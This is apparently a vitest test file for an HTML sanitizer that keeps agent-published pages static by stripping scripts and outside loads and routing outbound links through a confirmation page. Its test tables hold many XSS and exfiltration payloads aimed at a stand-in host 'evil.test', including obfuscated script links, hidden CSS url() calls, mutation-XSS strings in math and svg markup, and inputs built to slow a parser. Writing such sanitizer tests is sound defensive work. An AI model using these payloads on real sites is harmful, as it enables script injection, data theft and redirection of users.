// TEST_OVERVIEW: A static page is what a Restricted Agent may publish and what its viewer's browser draws: no script runs, nothing loads from an address, and a link out asks first. One cleaner names what it takes out, so the publish check and the view cannot disagree. A page of ordinary HTML, styles and inline pictures passes untouched.
import {
  askFirst,
  cleanHtml,
  staticDocument,
  staticFrameShell,
  staticPageRefusal,
} from "api-server-api/static-page";
import { describe, expect, it } from "vitest";

const linkFor = askFirst({
  leaving: "/leaving",
  isInside: (host) => host === "git.example.test",
  self: "",
});
const clean = (html: string) => cleanHtml(html, linkFor);
const kinds = (html: string) => clean(html).problems.map((p) => p.kind);

const REPORT = `<!doctype html><html lang="en"><head><title>Q3</title><meta charset="utf-8">
<style>@media (prefers-color-scheme: dark) { body { color: #fff } } .bar { fill: url(#g) }</style></head>
<body class="wide"><h1 id="top">Q3</h1><a href="#top">Up</a>
<img alt="logo" src="data:image/png;base64,AAAA">
<details><summary>More</summary><table><tr><td colspan="2">1</td></tr></table></details>
<svg viewBox="0 0 10 10"><title>Chart</title><defs><linearGradient id="g"><stop offset="0" stop-color="red"/></linearGradient></defs><path class="bar" d="M0 0L9 9"/></svg>
</body></html>`;

describe("a page that is static already", () => {
  // TEST_SCENARIO: an agent's ordinary report must publish, and look as written: styles, inline pictures, drawn charts, anchors and the attributes of the page's own body.
  it("passes with nothing taken out", () => {
    const page = clean(REPORT);
    expect(page.problems).toEqual([]);
    expect(page.body).toContain('viewBox="0 0 10 10"');
    expect(page.body).toContain("<linearGradient");
    expect(page.body).toContain("<title>Chart</title>");
    expect(page.body).toContain('href="#top"');
    expect(page.body).toContain("data:image/png;base64,AAAA");
    expect(page.bodyAttributes).toBe('<body class="wide">');
    expect(page.rootAttributes).toBe('<html lang="en">');
    expect(page.styles).toContain("prefers-color-scheme");
  });

  // TEST_SCENARIO: what the cleaner writes is read by a parser again, the browser's. A second reading must find nothing new, or markup hidden in the first one came alive.
  it("reads the same when cleaned again", () => {
    const once = clean(REPORT);
    const twice = clean(
      `${once.styles}${once.bodyAttributes}${once.body}</body>`,
    );
    expect(twice.body).toBe(once.body);
    expect(twice.problems).toEqual([]);
  });
});

describe("what a static page may not hold", () => {
  // TEST_SCENARIO: each of these runs code, loads from an address, holds another page or sends the page away, some written so that a search of the text would miss them.
  it.each([
    ["a script", "<script>fetch('//evil.test')</script>", "script"],
    ["an uppercase script", "<SCRIPT SRC=//evil.test/a.js></SCRIPT>", "script"],
    ["a script in a drawing", "<svg><script>1</script></svg>", "script"],
    ["a handler", '<img src="data:," onerror="x()">', "handler"],
    ["a handler with no quotes", "<body onload=x()>", "handler"],
    ["a script link", '<a href=" jav&#x09;ascript:x()">a</a>', "script-link"],
    ["an outside image", '<img src="https://evil.test/a?d=1">', "outside"],
    ["an address with no scheme", '<img src="//evil.test/a">', "outside"],
    [
      "a second candidate",
      '<img srcset="data:, 1x, https://evil.test/a 2x">',
      "outside",
    ],
    ["a video poster", '<video poster="https://evil.test/a">', "outside"],
    ["a stylesheet", '<link rel=stylesheet href="//evil.test">', "outside"],
    ["a name lookup", '<link rel=dns-prefetch href="//evil.test">', "outside"],
    ["a style import", '<style>@import "//evil.test";</style>', "outside"],
    ["a style address", '<p style="background:url(//evil.test)">', "outside"],
    [
      "an escaped style address",
      "<style>p{background:\\75\\72\\6c(//evil.test)}</style>",
      "outside",
    ],
    [
      "a style address behind a comment",
      "<style>p{background:/* a */url(//evil.test)}</style>",
      "outside",
    ],
    [
      "an image set",
      "<style>p{background:image-set('//evil.test' 1x)}</style>",
      "outside",
    ],
    [
      "an outside image in a drawing",
      '<svg><image href="https://evil.test/a"/></svg>',
      "outside",
    ],
    [
      "an outside part of a drawing",
      '<svg><use xlink:href="https://evil.test/a#b"/></svg>',
      "outside",
    ],
    [
      "a style address between two strings that look like a comment",
      `<style>a::before{content:"/*"} b{background:url(//evil.test)} c::before{content:"*/"}</style>`,
      "outside",
    ],
    [
      "a style address after a broken string",
      `<style>a{content:"x\nb{background:url(//evil.test)}</style>`,
      "outside",
    ],
    [
      "an address a variable hands to an image set",
      `<style>p{--a:"//evil.test";background:image-set(var(--a) 1x)}</style>`,
      "outside",
    ],
    [
      "an address another function hands to an image set",
      `<style>p{background:image-set(env(--a, "//evil.test") 1x)}</style>`,
      "outside",
    ],
    [
      "a style address after a comment mark that the end of a tag breaks",
      "<style></*{} p{background:url(//evil.test)} /**/</style>",
      "outside",
    ],
    [
      "a style address after a string that a form feed ends",
      "<style>p{content:'x\f; background:url(//evil.test); --a:'}</style>",
      "outside",
    ],
    [
      "a style address after a string that a carriage return ends",
      `<p style="content:'x&#13;; background:url(//evil.test); --a:'">`,
      "outside",
    ],
    [
      "a style address after a string that goes on over a line break",
      `<p style="content:'x\\&#13;&#10;y'; background:url(//evil.test); --a:''">`,
      "outside",
    ],
    [
      "a stylesheet that brings in another, whatever its address",
      `<style>@import url("data:text/css,p{background:url(//evil.test)}");</style>`,
      "outside",
    ],
    [
      "a page in a formula's picture",
      '<math><image href="data:text/html,<a href=//evil.test>x</a>"></image></math>',
      "outside",
    ],
    [
      "an outside mask of a drawing",
      '<svg><rect mask="url(https://evil.test/a)"/></svg>',
      "outside",
    ],
    ["a frame", '<iframe src="https://evil.test"></iframe>', "frame"],
    ["a frame of its own text", "<iframe srcdoc='<p>'></iframe>", "frame"],
    ["a form", '<form action="https://evil.test"></form>', "form"],
    [
      "a page that sends itself away",
      '<meta http-equiv="Refresh" content="0;url=https://evil.test">',
      "refresh",
    ],
    [
      "an animated link",
      '<svg><a><animate attributeName="href" to="https://evil.test"/></a></svg>',
      "element",
    ],
    ["a canvas, blank with no script", "<canvas></canvas>", "element"],
  ])("names %s and takes it out", (_name, html, kind) => {
    const page = clean(html);
    expect(page.problems.map((p) => p.kind)).toContain(kind);
    const shown = `${page.styles}${page.body}${page.bodyAttributes}`;
    expect(shown.replace(/\/leaving\?to=[^"]*"/g, "")).not.toMatch(
      /(?:src|srcset|poster|href|url\()=?["'(]?\s*(?:https?:)?\/\/evil|<script|\son\w+=|<iframe|<form|<meta|<animate|javascript:/i,
    );
  });

  // TEST_SCENARIO: text inside a drawing's style is markup to an HTML parser. Written back in place, it would come alive after the cleaning.
  it("never lets a drawing's style turn into markup", () => {
    const page = clean(
      '<svg><style>&lt;/style&gt;&lt;a href="https://evil.test"&gt;x</style></svg>',
    );
    expect(page.body).toBe("<svg></svg>");
    expect(page.styles.match(/<\/style/g)).toHaveLength(1);
    expect(page.styles.endsWith("</style>")).toBe(true);
  });

  // TEST_SCENARIO: an address a variable hands to an image set cannot be found in the text. A file's preview refuses nothing, so there the function that takes the variable has to go.
  it("takes the meaning from what would hand over a hidden address", () => {
    const page = clean(
      `<p style='--a:"//evil.test";background:image-set(var(--a) 1x)'>`,
    );
    expect(page.body).toContain("image-set(none(--a) 1x)");
  });

  // TEST_SCENARIO: stylesheets joined into one text read differently than each alone: a comment, a string or an address left open in one would take in the next, and a media query could do the same. Each is written as its own element.
  it("writes each stylesheet alone", () => {
    const page = clean(
      `<style>a{} /*</style><style media='url("'>"*/ p{color:red} "</style>`,
    );
    expect(page.problems).toEqual([]);
    expect(page.styles).toBe(
      `<style>a{} /*</style>\n<style media="url(&quot;">"*/ p{color:red} "</style>`,
    );
  });

  // TEST_SCENARIO: a style that only mentions an address, in a comment, a string or a namespace, loads nothing, and refusing it would send the agent after a problem that is not there.
  it("does not refuse an address a style never loads", () => {
    const css = `@namespace svg url(http://www.w3.org/2000/svg); /* url(//a.test) */ p{content:"url(//a.test)";background:url( "data:,x" )}`;
    const page = clean(`<style>${css}</style>`);
    expect(page.problems).toEqual([]);
    expect(page.styles).toBe(`<style>${css}</style>`);
  });

  // TEST_SCENARIO: browsers drop what an unloaded or data block holds without running it, so it is no reason to refuse a page.
  it("does not refuse what the browser ignores", () => {
    expect(
      kinds(
        '<link rel=icon href="data:,"><link rel=canonical href="https://a.test"><script type="application/json">{}</script><noscript><p>a</p></noscript><!-- c --><p data-x="1">',
      ),
    ).toEqual([]);
  });
});

describe("a page keeps what it wrote", () => {
  // TEST_SCENARIO: a dropped attribute changes a page with no word to the agent. These are the ones a page without scripts leans on: its theme, its CSS-only controls, its labels for screen readers and its formulas.
  it.each([
    `<html lang="en" data-theme="dark" style="--a: 1"><body class="b" bgcolor="#fff" id="x"></body></html>`,
    `<input type="radio" name="a" id="b" checked><label for="b">B</label>`,
    `<input placeholder="x">`,
    `<svg role="img" aria-label="Sales" aria-hidden="false" viewBox="0 0 9 9"></svg>`,
    `<table><tbody><tr><td rowspan="2" colspan="3">1</td></tr></tbody></table>`,
    `<math display="block"><mfrac linethickness="0"><mi mathvariant="bold">n</mi><mi>k</mi></mfrac></math>`,
    `<ol start="3" reversed><li value="9" tabindex="0">a</li></ol>`,
  ])("%s", (html) => {
    const page = clean(html);
    expect(page.problems).toEqual([]);
    const shown = html.startsWith("<html")
      ? `${page.rootAttributes}${page.bodyAttributes}${page.body}</body></html>`
      : page.body;
    expect(shown).toBe(html);
  });
});

describe("a page a browser reads otherwise than it is written", () => {
  // TEST_SCENARIO: the browser parses what the cleaner wrote. Where an element taken out decided how its children are read, text in an attribute came alive as tags on that second reading: a link to preconnect to, which no browser policy stops, and a link out with no question.
  it.each([
    `<math><mtext><mglyph><title><a title="</title><link rel=preconnect href=https://evil.test><a href=https://evil.test>x</a>"></a></title></mglyph></mtext></math>`,
    `<math><annotation-xml encoding="text/html"><div></div></annotation-xml><title><mi title="</title><link rel=preconnect href=https://evil.test>"></mi></title></math>`,
    `<math><mtext><mglyph><textarea><a title="</textarea><meta http-equiv=refresh content='0;url=https://evil.test'>"></a></textarea></mglyph></mtext></math>`,
    `<svg><desc><malignmark><title><b id="</title><base href=https://evil.test>"></b></title></malignmark></desc></svg>`,
  ])("shows what it checked: %s", (html) => {
    const page = clean(html);
    expect(page.problems.map((p) => p.kind)).toContain("element");
    const read = clean(`<!doctype html><body>${page.body}`);
    expect(read.body).toBe(page.body);
    expect(read.problems).toEqual([]);
    expect(page.body).not.toMatch(/<(?:link|meta|base)\b|href="https:/);
  });

  // TEST_SCENARIO: the cleaner itself makes shapes no parser writes, such as a link where a frame stood, inside another link. The browser pulls them apart, so the page is settled before it is shown, and stays whole.
  it("settles a page the cleaning itself bent", () => {
    const page = clean(
      '<a href="https://git.example.test/a"><iframe src="https://evil.test/f"></iframe>text</a>',
    );
    const read = clean(`<!doctype html><body>${page.body}`);
    expect(read.body).toBe(page.body);
    expect(page.body).toContain("text");
    expect(page.body).toContain("/leaving?to=https%3A%2F%2Fevil.test%2Ff");
  });

  // TEST_SCENARIO: a title and a text field hold text alone. An element inside one could end it early for a browser, with an end tag written in an attribute.
  it("keeps text alone in a title and a text field", () => {
    expect(
      clean('<svg><title>Sales <a title="</title>">2026</a></title></svg>')
        .body,
    ).toBe("<svg><title>Sales </title></svg>");
  });

  // TEST_SCENARIO: a browser drops the first line break of preformatted text. Settling must not eat one more blank line on each reading.
  it("keeps the blank lines a block of text starts with", () => {
    const page = clean("<pre>\n\n\n\n\n\n\n\na</pre>");
    expect(page.problems).toEqual([]);
    expect(page.body).toBe("<pre>\n\n\n\n\n\n\n\na</pre>");
  });
});

describe("a page made to slow the server down", () => {
  // TEST_SCENARIO: the cleaner runs in the server that everybody shares, on text an agent chose. The time must grow with the length alone, so a file of this size takes well under a second, never minutes.
  it.each([
    ["spaces in an address", `<img src="a${" ".repeat(300_000)}b">`],
    ["spaces in candidates", `<img srcset="a${" ".repeat(300_000)}b">`],
    ["open style addresses", `<style>${"url(".repeat(75_000)}</style>`],
    ["open style functions", `<style>${"image-set(".repeat(30_000)}</style>`],
    ["open comments", `<style>${"/*".repeat(150_000)}</style>`],
    ["escapes", `<style>${"\\7 ".repeat(100_000)}</style>`],
  ])("stays quick on %s", (_name, html) => {
    const started = performance.now();
    clean(html);
    expect(performance.now() - started).toBeLessThan(3_000);
  });
});

describe("links of a static page", () => {
  // TEST_SCENARIO: the app draws a page as `srcdoc`, where a bare `#name` means the app's own address, and a click would swap the page for a blocked one.
  it("keeps a link to a section on the page itself", () => {
    const inApp = askFirst({
      leaving: "/leaving",
      isInside: () => false,
      self: "about:srcdoc",
    });
    expect(cleanHtml('<a href="#b">b</a>', inApp).body).toBe(
      '<a href="about:srcdoc#b">b</a>',
    );
  });

  // TEST_SCENARIO: the page runs no script that could ask, so a link out points to the platform's question; a link inside the organization keeps its address, and one that names no web page opens nothing.
  it("sends a link out to the platform's question", () => {
    const { body, problems } = clean(
      '<a href="https://evil.test/?d=1&e=2" target="_self">out</a><a href="https://git.example.test/a">in</a><a href="mailto:a@b.test?body=x">mail</a><a href="next.html">none</a>',
    );
    expect(problems).toEqual([]);
    expect(body).toContain(
      '<a href="/leaving?to=https%3A%2F%2Fevil.test%2F%3Fd%3D1%26e%3D2" target="_blank" rel="noopener">out</a>',
    );
    expect(body).toContain('<a href="https://git.example.test/a"');
    expect(body).toContain('href="/leaving?to=mailto%3A');
    expect(body).toContain("<a>none</a>");
  });

  // TEST_SCENARIO: a workspace file cannot be refused, so where it names an outside picture the reader gets a link with its description.
  it("leaves a link where an outside picture was", () => {
    expect(clean('<img alt="chart" src="https://evil.test/c.png">').body).toBe(
      '<a href="/leaving?to=https%3A%2F%2Fevil.test%2Fc.png" target="_blank" rel="noopener">chart</a>',
    );
  });
});

describe("the document around it", () => {
  // TEST_SCENARIO: an attribute of the page's own root stands before the policy. Text in it that looks like the end of a tag must not swallow the policy.
  it("keeps the policy whatever the page's root says", () => {
    const html = staticDocument(
      clean(`<html id='x></div>' class='"></div><p>'><body id='"></div>'><p>a`),
      { title: "T" },
    );
    const again = cleanHtml(html, linkFor);
    expect(again.rootAttributes).toContain("></div>");
    expect(html).toMatch(
      /">\n<head>\n<meta http-equiv="Content-Security-Policy"/,
    );
    expect(again.body).toContain("<p>a</p>");
  });

  // TEST_SCENARIO: the browser's own rule is the second layer. It has to stand before anything of the page and allow no script, whatever the page wrote.
  it("puts the policy first", () => {
    const html = staticDocument(clean("<p>a</p>"), { title: '"><script>' });
    const policy = html.indexOf("Content-Security-Policy");
    expect(policy).toBeGreaterThan(0);
    expect(policy).toBeLessThan(html.indexOf("<title>"));
    expect(html).toContain("script-src 'none'");
    expect(html).not.toContain("<script>");
  });
});

describe("the frame the web app puts it in", () => {
  it("holds the page in a frame that loads nothing by address", () => {
    const shell = staticFrameShell(
      '<a href="https://outside.example/">x</a>',
      '"t',
    );
    expect(shell).toContain("frame-src 'none'");
    expect(shell).toContain(
      'srcdoc="&lt;a href=&quot;https://outside.example/&quot;&gt;x&lt;/a&gt;"',
    );
    expect(shell).not.toContain('title=""t"');
  });
});

describe("the refusal an agent reads", () => {
  // TEST_SCENARIO: the agent fixes the page from this text alone, so each entry has its line and what to do instead.
  it("names each problem with its line", () => {
    const text = staticPageRefusal(
      clean('<p>a</p>\n<img src="https://evil.test/c.png">\n<script>1</script>')
        .problems,
    );
    expect(text).toContain("line 2: it loads https://evil.test/c.png");
    expect(text).toContain("line 3: a script");
  });
});
